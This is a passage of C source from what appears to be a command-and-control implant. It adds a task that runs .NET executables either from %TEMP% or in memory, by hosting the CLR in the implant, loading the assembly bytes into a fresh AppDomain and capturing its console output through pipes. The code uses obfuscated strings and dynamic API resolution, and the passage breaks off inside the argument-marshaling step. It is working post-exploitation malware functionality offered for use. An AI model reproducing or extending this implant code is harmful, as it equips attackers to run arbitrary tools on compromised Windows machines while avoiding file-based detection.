#include "dotnet.h"

#include "pic_alloc.h"
#include "pic_api.h"
#include "pic_fmt.h"
#include "tasks.h"
#include "util.h"

#include <stddef.h>
#include <stdint.h>
#include <string.h>
#include <windows.h>

/*
 * .NET executable executors (wire task 23 "dotnet"; see docs/protocol.md
 * "Dotnet" and dotnet.h for the mode overview).
 *
 * subproc: the blob is written to %TEMP% and spawned through the shared
 * process runner (tasks.c's run_captured) - CreateProcess takes a path,
 * so this is the one place a target file lands on disk (deleted after
 * the run). Any launchable executable works, output/exit code/timeout
 * handling identical to every other spawned task.
 *
 * inline: the .NET Framework 4.x CLR is hosted IN the implant process
 * and the WHOLE feature is pure C - no helper assembly, no C# anywhere,
 * no file ever written:
 *
 *   CoInitializeEx (ole32, best effort)                  [once per process]
 *   CorBindToRuntimeEx(L"v4.0.30319", ..., CLSID_CorRuntimeHost,
 *                      IID_ICorRuntimeHost, &host)      [once per process]
 *   host->lpVtbl->Start(host)                           [once per process]
 *   SetStdHandle(STD_OUTPUT/ERROR_HANDLE, capture pipes)[once per process]
 *
 *   per task:
 *   ICorRuntimeHost::CreateDomain  -> a FRESH AppDomain (isolation
 *                                     between targets; UnloadDomain
 *                                     reclaims it afterwards)
 *   _AppDomain::Load_3(byte[])     -> the target image, straight from
 *                                     memory (no BSTR length limit)
 *   _Assembly::get_EntryPoint      -> the target's Main
 *   _MethodInfo::get_ToString      -> signature probe: adapts
 *                                     Main() / Main(string) /
 *                                     Main(string[]), void or int
 *   _MethodInfo::Invoke_3          -> run it (instance = VT_NULL)
 *   ICorRuntimeHost::UnloadDomain  -> best effort
 *
 * Every step is a typed COM vtable call against the mscorlib interop
 * layouts (IDispatch's 7 slots first, then the interface's own methods -
 * the slot numbers were verified against go-clr's and Donut's
 * mscorlib.tlh-derived vtable declarations; no IDispatch, no type
 * library, no mscorlib.tlb). IO redirection is pure C too: .NET's
 * Console binds to the process std handles on FIRST use and keeps that
 * binding for the process lifetime, so two process-lifetime pipes are
 * installed via SetStdHandle BEFORE the first Invoke; per-task reader
 * threads (WaitForMultipleObjects on the pipe + a stop event) drain
 * them while the target runs and do a final drain after it returns.
 * Redirected Console output uses the console OEM codepage, so the
 * captured streams are OEM-decoded like every spawned-task stream.
 *
 * The runtime is loaded once and REUSED by later inline tasks (the
 * Framework CLR is not unloadable outside process exit); only the
 * per-task AppDomain is unloaded. Inline runs synchronously on the
 * beacon thread like bof: a long-running tool blocks that check-in
 * cycle (no kill/timeout in v1).
 */

/* ------------------------------------------------------------------ */
/* mscoree hosting declarations (mirror the SDK's MSCorEE.idl; the      */
/* GUIDs are spelled out because the -nostdlib builds link no uuid      */
/* import lib - the gdiplus precedent in tasks.c does the same)         */
/* ------------------------------------------------------------------ */

/* ICorRuntimeHost - the CLASSIC host interface. The v4 ICLRRuntimeHost
 * only exposes ExecuteInDefaultAppDomain (needs a PATH to some assembly,
 * exactly the file write this mode eliminates); the classic host exposes
 * CreateDomain/UnloadDomain, which is what the per-task domain needs.
 * Vtable order mirrors MSCorEE.idl exactly (IUnknown's three slots
 * first); only Start/CreateDomain/UnloadDomain are called, the rest is
 * declared so the slots line up. */
typedef struct ICorRuntimeHostVtbl {
    HRESULT(WINAPI *QueryInterface)(void *, REFIID, void **);
    ULONG(WINAPI *AddRef)(void *);
    ULONG(WINAPI *Release)(void *);
    HRESULT(WINAPI *CreateLogicalThreadState)(void *);
    HRESULT(WINAPI *DeleteLogicalThreadState)(void *);
    HRESULT(WINAPI *SwitchInLogicalThreadState)(void *, DWORD *);
    HRESULT(WINAPI *SwitchOutLogicalThreadState)(void *, DWORD **);
    HRESULT(WINAPI *LocksHeldByLogicalThread)(void *, DWORD *);
    HRESULT(WINAPI *MapFile)(void *, HANDLE, HMODULE *);
    HRESULT(WINAPI *GetConfiguration)(void *, void **);
    HRESULT(WINAPI *Start)(void *);
    HRESULT(WINAPI *Stop)(void *);
    HRESULT(WINAPI *CreateDomain)(void *, LPCWSTR, void *, void **);
    HRESULT(WINAPI *GetDefaultDomain)(void *, void **);
    HRESULT(WINAPI *EnumDomains)(void *, void *);
    HRESULT(WINAPI *NextDomain)(void *, void *, void **);
    HRESULT(WINAPI *CloseEnum)(void *, void *);
    HRESULT(WINAPI *CreateDomainEx)(void *, void *, void *, void **);
    HRESULT(WINAPI *CreateDomainSetup)(void *, void **);
    HRESULT(WINAPI *CreateEvidence)(void *, void **);
    HRESULT(WINAPI *UnloadDomain)(void *, void *);
} ICorRuntimeHostVtbl;

typedef struct ICorRuntimeHost {
    const ICorRuntimeHostVtbl *lpVtbl;
} ICorRuntimeHost;

/* MSCorEE.idl: CLSID_CorRuntimeHost cb2f6723-... / IID_ICorRuntimeHost
 * cb2f6722-..., both ...-9c40-00c04fa30a3e. */
static const GUID k_clsid_cor_runtime_host =
    {0xcb2f6723, 0xab3a, 0x11d2, {0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e}};
static const GUID k_iid_cor_runtime_host =
    {0xcb2f6722, 0xab3a, 0x11d2, {0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e}};

/*
 * The mscorlib interop interfaces, laid out from their IDispatch-prefixed
 * vtables: IDispatch occupies slots 0-6, the interface's own methods
 * start at slot 7. Slot numbers verified against go-clr's and Donut's
 * mscorlib.tlh-derived declarations:
 *
 *   _AppDomain::Load_3        = 45  Load(byte[] rawAssembly) -> Assembly
 *   _Assembly::get_EntryPoint = 16  -> MethodInfo
 *   _MethodInfo::get_ToString =  7  -> the signature as BSTR
 *   _MethodInfo::Invoke_3     = 37  Invoke(Object, object[], out VARIANT)
 *
 * The IUnknown* CreateDomain hands back is QI'd for IID_AppDomain
 * (the typed _AppDomain interface - go-clr's GetAppDomain does the same
 * after GetDefaultDomain).
 */
typedef struct _AppDomainVtbl {
    IDispatchVtbl idisp; /* slots 0-6 */
    void *pad[38];       /* slots 7-44 (AppDomain's own methods) */
    HRESULT(WINAPI *Load_3)(void *, SAFEARRAY *, void **);
} _AppDomainVtbl;

typedef struct _AppDomain {
    const _AppDomainVtbl *lpVtbl;
} _AppDomain;

typedef struct _AssemblyVtbl {
    IDispatchVtbl idisp; /* 0-6 */
    void *pad[9];        /* 7-15 */
    HRESULT(WINAPI *get_EntryPoint)(void *, void **);
} _AssemblyVtbl;

typedef struct _Assembly {
    const _AssemblyVtbl *lpVtbl;
} _Assembly;

typedef struct _MethodInfoVtbl {
    IDispatchVtbl idisp; /* 0-6 */
    HRESULT(WINAPI *get_ToString)(void *, BSTR *); /* 7 */
    void *pad[29];       /* 8-36 */
    /* 37: Invoke(Object instance, SAFEARRAY object[] parameters,
     * out VARIANT result). The instance rides BY VALUE (a static
     * entry point passes VT_NULL - Donut and go-clr do the same). */
    HRESULT(WINAPI *Invoke_3)(void *, VARIANT, SAFEARRAY *, VARIANT *);
} _MethodInfoVtbl;

typedef struct _MethodInfo {
    const _MethodInfoVtbl *lpVtbl;
} _MethodInfo;

/* _AppDomain (mscorlib): what CreateDomain's IUnknown* QI's to. */
static const GUID k_iid_app_domain =
    {0x05f696dc, 0x2b29, 0x3663,
     {0xad, 0x8b, 0xc4, 0x38, 0x9c, 0xf2, 0xa7, 0x13}};

/* mscoree/ole32 entry points, resolved via LoadLibraryA + GetProcAddress
 * (the gdiplus precedent - no import table). */
typedef HRESULT(WINAPI *fn_cor_bind_to_runtime_ex)(LPCWSTR, LPCWSTR, DWORD,
                                                   const GUID *, const GUID *,
                                                   void **);
typedef HRESULT(WINAPI *fn_co_initialize_ex)(void *, DWORD);

/* Layout guards: every vtable slot we call must sit at the index the
 * interop layouts dictate (IDispatch's 7 slots first), and each vtable
 * must span exactly its slot count. A host-header change that reflows
 * IDispatchVtbl - or a wrong pad count - trips these at compile time.
 * (The offsets pin the slots we actually USE; the total sizes catch
 * trailing-slot drift. -std=c11, so _Static_assert is available.) */
_Static_assert(sizeof(IDispatchVtbl) == 7 * sizeof(void*),
               "IDispatchVtbl reflowed");
_Static_assert(offsetof(ICorRuntimeHostVtbl, CreateDomain) == 12 * sizeof(void *),
               "ICorRuntimeHost::CreateDomain moved");
_Static_assert(offsetof(ICorRuntimeHostVtbl, UnloadDomain) == 20 * sizeof(void *),
               "ICorRuntimeHost::UnloadDomain moved");
_Static_assert(sizeof(_AppDomainVtbl) == 46 * sizeof(void *),
               "_AppDomain vtable size drifted");
_Static_assert(offsetof(_AppDomainVtbl, Load_3) == 45 * sizeof(void *),
               "_AppDomain::Load_3 slot drifted");
_Static_assert(sizeof(_AssemblyVtbl) == 17 * sizeof(void *),
               "_Assembly vtable size drifted");
_Static_assert(offsetof(_AssemblyVtbl, get_EntryPoint) == 16 * sizeof(void *),
               "_Assembly::get_EntryPoint slot drifted");
_Static_assert(sizeof(_MethodInfoVtbl) == 38 * sizeof(void *),
               "_MethodInfo vtable size drifted");
_Static_assert(offsetof(_MethodInfoVtbl, get_ToString) == 7 * sizeof(void *),
               "_MethodInfo::get_ToString slot drifted");
_Static_assert(offsetof(_MethodInfoVtbl, Invoke_3) == 37 * sizeof(void *),
               "_MethodInfo::Invoke_3 slot drifted");

/* Process-lifetime hosting state: the runtime loads once and stays (the
 * Framework CLR is not unloadable short of process exit), and with it
 * the capture pipes Console writes into for EVERY inline task. The
 * AppDomains are per-task (created, loaded into, unloaded). */
static ICorRuntimeHost *g_runtime_host;
static int g_com_initialized;
static unsigned long g_domain_serial; /* AppDomain friendly-name suffix */

#define DN_FAIL(...)                                               \
    do {                                                           \
        pic_snprintf((err), (errlen), __VA_ARGS__);                \
        (err)[(errlen) - 1] = '\0';                                \
        return -1;                                                 \
    } while (0)

/* ------------------------------------------------------------------ */
/* PE sniff                                                            */
/* ------------------------------------------------------------------ */

static uint16_t dn_rd16(const unsigned char *p)
{
    return (uint16_t)((uint16_t)p[0] | (uint16_t)((uint16_t)p[1] << 8));
}

static uint32_t dn_rd32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

/*
 * 1 when the blob is a PE image carrying a non-empty COM descriptor
 * directory (data directory index 14) - i.e. a managed assembly. Every
 * read is bounds-checked; anything short or malformed reads as "not
 * managed" and the caller fails the task with guidance.
 */
static int dotnet_is_managed(const void *blob, size_t len)
{
    const unsigned char *f = (const unsigned char *)blob;
    if (len < 0x40) {
        return 0;
    }
    if (f[0] != 'M' || f[1] != 'Z') {
        return 0;
    }
    uint32_t pe = dn_rd32(f + 0x3c);
    if ((size_t)pe + 24 > len || dn_rd32(f + pe) != 0x00004550u /* PE\0\0 */) {
        return 0;
    }
    const unsigned char *oh = f + pe + 24; /* optional header */
    /* The magic itself must be INSIDE the buffer: a blob ending exactly
     * at the optional header used to read two bytes past it (and a
     * truncated optional header could false-positive as managed by
     * reading the section table as the directory). */
    if ((size_t)(oh - f) + 2 > len) {
        return 0;
    }
    uint16_t magic = dn_rd16(oh);
    size_t dd_off; /* COM descriptor directory entry (index 14) in oh */
    if (magic == 0x020b) {        /* PE32+ */
        dd_off = 112 + 14 * 8;
    } else if (magic == 0x010b) { /* PE32 */
        dd_off = 96 + 14 * 8;
    } else {
        return 0;
    }
    uint16_t optsize = dn_rd16(f + pe + 20);
    if ((size_t)optsize < dd_off + 8) {
        return 0; /* the header does not declare that far */
    }
    size_t dd = (size_t)(oh - f) + dd_off;
    if (dd + 8 > len) {
        return 0;
    }
    return dn_rd32(f + dd) != 0 || dn_rd32(f + dd + 4) != 0; /* RVA or size */
}

/* ------------------------------------------------------------------ */
/* inline: CLR hosting                                                 */
/* ------------------------------------------------------------------ */

/* Initializes COM on the calling thread (the hosting APIs expect it).
 * Best effort: an already-initialized thread (S_FALSE) or a mode clash
 * (RPC_E_CHANGED_MODE) are both fine, and a missing ole32 is not fatal -
 * CorBindToRuntimeEx initializes COM itself in the common case. Called
 * at most once per process. */
static void dotnet_com_init(void)
{
    if (g_com_initialized) {
        return;
    }
    g_com_initialized = 1;
    char mod[PIC_XSTR_MAX_LEN + 1];
    PIC_XSTR(mod, ole32_dll);
    HMODULE ole32 = api.LoadLibraryA(mod);
    if (!ole32) {
        return;
    }
    PIC_XSTR(mod, CoInitializeEx);
    fn_co_initialize_ex p =
        (fn_co_initialize_ex)(void *)api.GetProcAddress(ole32, mod);
    if (p) {
        p(NULL, 0 /* COINIT_MULTITHREADED */);
    }
}

/* Loads (once per process) and starts the .NET Framework 4.x runtime;
 * later calls reuse g_runtime_host. 0 on success, -1 with err filled. */
static int dotnet_runtime(char *err, size_t errlen)
{
    if (g_runtime_host) {
        return 0;
    }
    dotnet_com_init();

    char mod[PIC_XSTR_MAX_LEN + 1];
    PIC_XSTR(mod, mscoree_dll);
    HMODULE mscoree = api.LoadLibraryA(mod);
    if (!mscoree) {
        DN_FAIL("mscoree.dll could not be loaded (error %lu) - is .NET "
                "Framework 4.x installed?",
                (unsigned long)api.GetLastError());
    }
    PIC_XSTR(mod, CorBindToRuntimeEx);
    fn_cor_bind_to_runtime_ex bind =
        (fn_cor_bind_to_runtime_ex)(void *)api.GetProcAddress(mscoree, mod);
    if (!bind) {
        DN_FAIL("mscoree.dll is missing CorBindToRuntimeEx");
    }

    ICorRuntimeHost *host = NULL;
    HRESULT hr = bind(L"v4.0.30319", NULL, 0 /* default startup flags */,
                      &k_clsid_cor_runtime_host, &k_iid_cor_runtime_host,
                      (void **)&host);
    if (FAILED(hr) || !host) {
        DN_FAIL("CorBindToRuntimeEx(v4.0.30319) failed (0x%08lX)",
                (unsigned long)hr);
    }
    hr = host->lpVtbl->Start(host);
    if (FAILED(hr)) {
        host->lpVtbl->Release(host);
        DN_FAIL("ICorRuntimeHost::Start failed (0x%08lX)", (unsigned long)hr);
    }
    g_runtime_host = host;
    return 0;
}

/* ------------------------------------------------------------------ */
/* oleaut32: VARIANT/SAFEARRAY/BSTR plumbing for the typed chain        */
/* ------------------------------------------------------------------ */

typedef BSTR(WINAPI *fn_sys_alloc_string)(const OLECHAR *);
typedef void(WINAPI *fn_sys_free_string)(BSTR);
typedef SAFEARRAY *(WINAPI *fn_safe_array_create_vector)(VARTYPE, LONG, ULONG);
typedef HRESULT(WINAPI *fn_safe_array_access_data)(SAFEARRAY *, void **);
typedef HRESULT(WINAPI *fn_safe_array_unaccess_data)(SAFEARRAY *);
typedef HRESULT(WINAPI *fn_safe_array_destroy)(SAFEARRAY *);

static struct {
    fn_sys_alloc_string SysAllocString;
    fn_sys_free_string SysFreeString;
    fn_safe_array_create_vector SafeArrayCreateVector;
    fn_safe_array_access_data SafeArrayAccessData;
    fn_safe_array_unaccess_data SafeArrayUnaccessData;
    fn_safe_array_destroy SafeArrayDestroy;
} g_oa;

/* Resolves the oleaut32 exports once (the module ships with every
 * Windows install). 0 on success, -1 with err filled. */
static int dotnet_oa_init(char *err, size_t errlen)
{
    if (g_oa.SafeArrayCreateVector) {
        return 0;
    }
    char mod[PIC_XSTR_MAX_LEN + 1];
    PIC_XSTR(mod, oleaut32_dll);
    HMODULE oa = api.LoadLibraryA(mod);
    if (!oa) {
        DN_FAIL("oleaut32.dll could not be loaded (error %lu)",
                (unsigned long)api.GetLastError());
    }
#define OA(field, type, name)                                             \
    do {                                                                 \
        PIC_XSTR(mod, name);                                             \
        g_oa.field = (type)(void *)api.GetProcAddress(oa, mod);          \
        if (!g_oa.field) {                                               \
            DN_FAIL("oleaut32.dll is missing %s", mod);                  \
        }                                                                \
    } while (0)
    OA(SysAllocString, fn_sys_alloc_string, SysAllocString);
    OA(SysFreeString, fn_sys_free_string, SysFreeString);
    OA(SafeArrayCreateVector, fn_safe_array_create_vector, SafeArrayCreateVector);
    OA(SafeArrayAccessData, fn_safe_array_access_data, SafeArrayAccessData);
    OA(SafeArrayUnaccessData, fn_safe_array_unaccess_data, SafeArrayUnaccessData);
    OA(SafeArrayDestroy, fn_safe_array_destroy, SafeArrayDestroy);
#undef OA
    return 0;
}

/* UTF-8 -> UTF-16 (xmalloc'd, NULL on failure). */
static wchar_t *dotnet_to_wide(const char *s)
{
    int wlen = api.MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (wlen <= 0) {
        return NULL;
    }
    wchar_t *w = (wchar_t *)xmalloc((size_t)wlen * sizeof(wchar_t));
    if (!w) {
        return NULL;
    }
    if (api.MultiByteToWideChar(CP_UTF8, 0, s, -1, w, wlen) == 0) {
        xfree(w);
        return NULL;
    }
    return w;
}

/* UTF-16 -> UTF-8 (xmalloc'd, NULL on failure) - for the entry-point
 * signature text that rides back from get_ToString. */
static char *dotnet_to_utf8(const wchar_t *s)
{
    int len = api.WideCharToMultiByte(CP_UTF8, 0, s, -1, NULL, 0, NULL, NULL);
    if (len <= 0) {
        return NULL;
    }
    char *u = (char *)xmalloc((size_t)len);
    if (!u) {
        return NULL;
    }
    if (api.WideCharToMultiByte(CP_UTF8, 0, s, -1, u, len, NULL, NULL) == 0) {
        xfree(u);
        return NULL;
    }
    return u;
}

/* ------------------------------------------------------------------ */
/* inline: IO redirection (pure C)                                      */
/* ------------------------------------------------------------------ */

/*
 * .NET's Console binds to the process std handles on FIRST use and keeps
 * that binding for the process lifetime, so per-task pipes would only
 * ever capture the FIRST inline task's output: the capture pipes must be
 * installed with SetStdHandle BEFORE the first Invoke and live as long
 * as the runtime. The write ends therefore never close (short of process
 * exit), which also means a task that outgrows the pipe buffer never
 * blocks: the per-task reader threads below drain continuously while the
 * target runs, and do one final drain after it returns (stop event).
 */
static HANDLE g_pipe_out_read, g_pipe_out_write;
static HANDLE g_pipe_err_read, g_pipe_err_write;
static HANDLE g_stop_event; /* manual-reset, pulsed per task */
static int g_io_ready;
/* The process standard handles as they were BEFORE the first inline
 * task: restored after every task's reader join, so the redirection is
 * the task's contract and not a process-wide side effect (util.c's
 * console/debug output used to vanish into an undrained pipe after the
 * first inline task). */
static HANDLE g_std_out_orig, g_std_err_orig;
static int g_std_saved;

typedef struct {
    HANDLE  h_read;
    strbuf *sb;          /* heap strbuf owned by this arg */
    int     truncated;
    int     orphan;      /* 1: thread reclaims on exit */
    volatile LONG lock;  /* guards sb/truncated against the snapshot */
} dn_reader_arg;

/* Drains one capture pipe: reads whenever data is available, and exits
 * only once the task's stop event has fired AND the pipe is empty (the
 * stragglers written just before Invoke returned are drained first).
 * Unlike tasks.c's EOF-based reader the write ends never close - the
 * pipes are process-lifetime. The thread's lifetime owns the argument
 * AND the output buffer (a timed-out join used to leave it reading the
 * caller's dead stack): on join timeout the capture is orphaned and the
 * thread reclaims it on exit. */
static DWORD WINAPI dn_reader_thread(LPVOID param)
{
    dn_reader_arg *arg = (dn_reader_arg *)param;
    HANDLE hs[2] = {arg->h_read, g_stop_event};
    char buf[8192];

    for (;;) {
        DWORD avail = 0;
        if (!api.PeekNamedPipe(arg->h_read, NULL, 0, NULL, &avail, NULL)) {
            break; /* handle invalid/closed */
        }
        if (avail == 0) {
            DWORD w = api.WaitForMultipleObjects(2, hs, FALSE, INFINITE);
            if (w == WAIT_OBJECT_0 + 1) {
                if (!api.PeekNamedPipe(arg->h_read, NULL, 0, NULL, &avail,
                                       NULL) ||
                    avail == 0) {
                    break; /* stopped and empty: done */
                }
                continue; /* stopped with stragglers: drain those first */
            }
            if (w == WAIT_FAILED) {
                break;
            }
            continue; /* readable (or spurious): loop re-checks */
        }
        DWORD got = 0;
        if (!api.ReadFile(arg->h_read, buf, sizeof(buf), &got, NULL) ||
            got == 0) {
            break;
        }
        /* Lock: a timed-out join snapshots the capture concurrently. */
        while (InterlockedCompareExchange(&arg->lock, 1, 0) != 0) {
            api.Sleep(0);
        }
        if (arg->sb->len < IMPLANT_MAX_OUTPUT) {
            size_t room = IMPLANT_MAX_OUTPUT - arg->sb->len;
            size_t take = got < room ? got : room;
            sb_append(arg->sb, buf, take);
            if (take < got) {
                arg->truncated = 1;
            }
        } else {
            arg->truncated = 1;
        }
        InterlockedExchange(&arg->lock, 0);
    }
    if (arg->orphan) {
        sb_free(arg->sb);
        xfree(arg->sb);
        xfree(arg);
    }
    return 0;
}

/* Joins one reader thread and folds its capture into *dest (snapshot
 * under the capture lock on timeout). Returns 1 when the caller owns
 * arg->sb/arg (thread exited), 0 when the orphaned thread does. */
static int dn_reader_join(HANDLE t, dn_reader_arg *arg, strbuf *dest)
{
    if (t) {
        if (api.WaitForSingleObject(t, 5000) == WAIT_OBJECT_0) {
            api.CloseHandle(t);
        } else {
            while (InterlockedCompareExchange(&arg->lock, 1, 0) != 0) {
                api.Sleep(0);
            }
            if (arg->sb->len) {
                sb_append(dest, arg->sb->data, arg->sb->len);
            }
            if (arg->truncated) {
                sb_appendf(dest, "\n...[truncated]");
            }
            InterlockedExchange(&arg->lock, 0);
            arg->orphan = 1;
            api.CloseHandle(t);
            return 0;
        }
    }
    if (arg->sb->len) {
        sb_append(dest, arg->sb->data, arg->sb->len);
    }
    if (arg->truncated) {
        sb_appendf(dest, "\n...[truncated]");
    }
    return 1;
}

/* Creates the process-lifetime capture pipes + stop event and binds the
 * pipes as the process std handles (once - see the comment above). */
static int dotnet_io_init(char *err, size_t errlen)
{
    if (g_io_ready) {
        return 0;
    }
    SECURITY_ATTRIBUTES sa;
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = NULL;
    sa.bInheritHandle = FALSE; /* nothing inherits them; Console binds
                                * through SetStdHandle, not inheritance */
    if (!api.CreatePipe(&g_pipe_out_read, &g_pipe_out_write, &sa, 0) ||
        !api.CreatePipe(&g_pipe_err_read, &g_pipe_err_write, &sa, 0)) {
        if (g_pipe_out_read) api.CloseHandle(g_pipe_out_read);
        if (g_pipe_out_write) api.CloseHandle(g_pipe_out_write);
        if (g_pipe_err_read) api.CloseHandle(g_pipe_err_read);
        if (g_pipe_err_write) api.CloseHandle(g_pipe_err_write);
        g_pipe_out_read = g_pipe_out_write = NULL;
        g_pipe_err_read = g_pipe_err_write = NULL;
        DN_FAIL("CreatePipe failed (error %lu)",
                (unsigned long)api.GetLastError());
    }
    g_stop_event = api.CreateEventA(NULL, TRUE /* manual reset */, FALSE, NULL);
    if (!g_stop_event) {
        api.CloseHandle(g_pipe_out_read);
        api.CloseHandle(g_pipe_out_write);
        api.CloseHandle(g_pipe_err_read);
        api.CloseHandle(g_pipe_err_write);
        g_pipe_out_read = g_pipe_out_write = NULL;
        g_pipe_err_read = g_pipe_err_write = NULL;
        DN_FAIL("CreateEvent failed (error %lu)",
                (unsigned long)api.GetLastError());
    }
    /* Remember the process standard handles ONCE (before the first
     * redirection): every inline task restores them after its reader
     * join, so the capture is the task's contract, not a process-wide
     * side effect. */
    if (!g_std_saved && api.GetStdHandle) {
        g_std_out_orig = api.GetStdHandle(STD_OUTPUT_HANDLE);
        g_std_err_orig = api.GetStdHandle(STD_ERROR_HANDLE);
        g_std_saved = 1;
    }
    g_io_ready = 1;
    return 0;
}

/* Binds the capture pipes as the process std handles for the duration
 * of one inline task (Console caches the handle on first use, so the
 * bind must precede the Invoke). */
static void dn_bind_std(int bind)
{
    if (!api.SetStdHandle) {
        return;
    }
    if (bind) {
        api.SetStdHandle(STD_OUTPUT_HANDLE, g_pipe_out_write);
        api.SetStdHandle(STD_ERROR_HANDLE, g_pipe_err_write);
    } else if (g_std_saved) {
        api.SetStdHandle(STD_OUTPUT_HANDLE, g_std_out_orig);
        api.SetStdHandle(STD_ERROR_HANDLE, g_std_err_orig);
    }
}

/* ------------------------------------------------------------------ */
/* inline: signature probe                                              */
/* ------------------------------------------------------------------ */

/*
 * Classifies the entry point's signature as reported by
 * _MethodInfo::get_ToString - "Void Main()" / "Int32 Main(System.String[]
 * args)" (the Framework includes parameter names; mono does not).
 * Returns:
 *   0   no parameters           (Invoke with a NULL object[])
 *   1   one string parameter    (marshals argv[0], or "")
 *   2   one string[] parameter  (marshals all of argv, possibly none)
 *   -1  any other shape (unsupported inline - use subproc)
 */
static int dn_classify_signature(const char *sig)
{
    const char *open = strchr(sig, '(');
    const char *close;
    const char *last_sp = NULL;
    int depth = 0, nparams = 1;

    if (!open) {
        return -1;
    }
    close = strrchr(sig, ')');
    if (!close || close <= open) {
        return -1;
    }
    open++;
    /* Trim whitespace around the parameter list. */
    while (open < close && (*open == ' ' || *open == '\t')) {
        open++;
    }
    while (close > open && (close[-1] == ' ' || close[-1] == '\t')) {
        close--;
    }
    if (open == close) {
        return 0; /* "Main()" - zero parameters */
    }

    /* Parameter count: top-level commas only, depth-tracked through <>
     * and [] so generic/array-typed parameters survive. */
    for (const char *p = open; p < close; p++) {
        if (*p == '<' || *p == '[') {
            depth++;
        } else if (*p == '>' || *p == ']') {
            depth--;
        } else if (*p == ',' && depth == 0) {
            nparams++;
        }
    }
    if (nparams != 1) {
        return -1;
    }

    /* The parameter TYPE is everything up to the last space (a parameter
     * name present) or the whole text (no name at all). */
    for (const char *p = open; p < close; p++) {
        if (*p == ' ' || *p == '\t') {
            last_sp = p;
        }
    }
    const char *ty_end = last_sp ? last_sp : close;
    size_t typlen = (size_t)(ty_end - open);
    if ((typlen == 15 && memcmp(open, "System.String[]", 15) == 0) ||
        (typlen == 8 && memcmp(open, "String[]", 8) == 0)) {
        return 2;
    }
    if ((typlen == 13 && memcmp(open, "System.String", 13) == 0) ||
        (typlen == 6 && memcmp(open, "String", 6) == 0)) {
        return 1;
    }
    return -1;
}

/* ------------------------------------------------------------------ */
/* inline: the typed COM load/invoke chain                              */
/* ------------------------------------------------------------------ */

/*
 * The whole per-task chain on a FRESH AppDomain:
 *
 *   CreateDomain        -> a domain of its own (isolation between
 *                          targets; UnloadDomain below reclaims it)
 *   _AppDomain::Load_3  -> the raw image bytes (byte[] - straight from
 *                          memory, no BSTR length limit)
 *   get_EntryPoint / get_ToString
 *                        -> the entry point + its signature, classified
 *                          (Main() / Main(string) / Main(string[]))
 *   argv marshaling     -> the go-clr nesting: the object[] Invoke
 *                          wants is a 1-element SAFEARRAY(VT_VARIANT)
 *                          whose element IS the parameter itself
 *                          (VT_ARRAY|VT_BSTR for string[], VT_BSTR for
 *                          string); zero-parameter Mains pass NULL
 *   _MethodInfo::Invoke_3 (instance = VT_NULL: the entry is static)
 *   UnloadDomain        -> best effort
 *
 * Every COM reference / safearray / BSTR created here is released or
 * destroyed here. *step_out names the failing step; on an unsupported
 * Main shape *sig_out receives a heap copy of the signature text (the
 * caller frees it).
 */
static HRESULT dotnet_chain(const void *file, size_t file_len, int argc,
                            char **argv, int *exit_out, const char **step_out,
                            char **sig_out)
{
    SAFEARRAY *sa_image = NULL, *sa_bstr = NULL, *sa_params = NULL;
    BSTR *bstrs = NULL;
    wchar_t **wargv = NULL;
    void *dom_unk = NULL, *ad_unk = NULL, *asm_unk = NULL, *mi_unk = NULL;
    BSTR sig_b = NULL;
    char *sig_txt = NULL;
    HRESULT hr = E_FAIL;
    int shape = -1;      /* dn_classify_signature result */
    int nparams = 0;     /* BSTRs marshaled (shape 1: 1, shape 2: argc) */
    int bstrs_in_sa = 0; /* the BSTRs ride in sa_bstr, which owns them */

    *step_out = "?";
    *sig_out = NULL;
    *exit_out = -1;

    /* -- the image bytes ride as a VT_UI1 SAFEARRAY (a byte[] parameter) -- */
    *step_out = "AppDomain.Load (image)";
    sa_image = g_oa.SafeArrayCreateVector(VT_UI1, 0, (ULONG)file_len);
    if (!sa_image) {
        hr = E_OUTOFMEMORY;
        goto done;
    }
    void *pv = NULL;
    hr = g_oa.SafeArrayAccessData(sa_image, &pv);
    if (FAILED(hr)) {
        goto done;
    }
    if (file_len) {
        memcpy(pv, file, file_len);
    }
    g_oa.SafeArrayUnaccessData(sa_image);

    /* -- a FRESH AppDomain per task: isolation between targets, and the
     * UnloadDomain below reclaims what the run loaded -- */
    *step_out = "CreateDomain";
    char prefix[PIC_XSTR_MAX_LEN + 1];
    PIC_XSTR(prefix, Geode_);
    char dom_name[48];
    pic_snprintf(dom_name, sizeof(dom_name), "%s%lu", prefix,
                 (unsigned long)++g_domain_serial);
    wchar_t *dom_name_w = dotnet_to_wide(dom_name);
    if (!dom_name_w) {
        hr = E_OUTOFMEMORY;
        goto done;
    }
    hr = g_runtime_host->lpVtbl->CreateDomain(g_runtime_host, dom_name_w,
                                              NULL /* identity */, &dom_unk);
    xfree(dom_name_w);
    if (FAILED(hr)) {
        goto done;
    }
    hr = ((IUnknown *)dom_unk)
             ->lpVtbl->QueryInterface(dom_unk, &k_iid_app_domain, &ad_unk);
    if (FAILED(hr)) {
        goto done;
    }
    _AppDomain *domain = (_AppDomain *)ad_unk;

    /* -- Load_3: raw image bytes -> Assembly -- */
    *step_out = "AppDomain.Load";
    hr = domain->lpVtbl->Load_3(domain, sa_image, &asm_unk);
    if (FAILED(hr)) {
        goto done;
    }
    _Assembly *assembly = (_Assembly *)asm_unk;

    /* -- the entry point -- */
    *step_out = "Assembly.get_EntryPoint";
    hr = assembly->lpVtbl->get_EntryPoint(assembly, &mi_unk);
    if (FAILED(hr)) {
        goto done;
    }
    _MethodInfo *method = (_MethodInfo *)mi_unk;

    /* -- signature probe: what shape of Main is this? -- */
    *step_out = "MethodInfo.get_ToString";
    hr = method->lpVtbl->get_ToString(method, &sig_b);
    if (FAILED(hr)) {
        goto done;
    }
    sig_txt = dotnet_to_utf8(sig_b);
    g_oa.SysFreeString(sig_b);
    sig_b = NULL;
    shape = dn_classify_signature(sig_txt ? sig_txt : "");
    if (shape < 0) {
        *sig_out = sig_txt;
        sig_txt = NULL; /* the caller frees it (error message) */
        hr = E_FAIL;
        goto done;
    }

    /* -- marshal argv per the shape -- */
    if (shape >= 1) {
        nparams = shape == 2 ? argc : 1; /* string: one param, "" if none */
        wargv = (wchar_t **)xcalloc((size_t)(nparams ? nparams : 1),
                                    sizeof(*wargv));
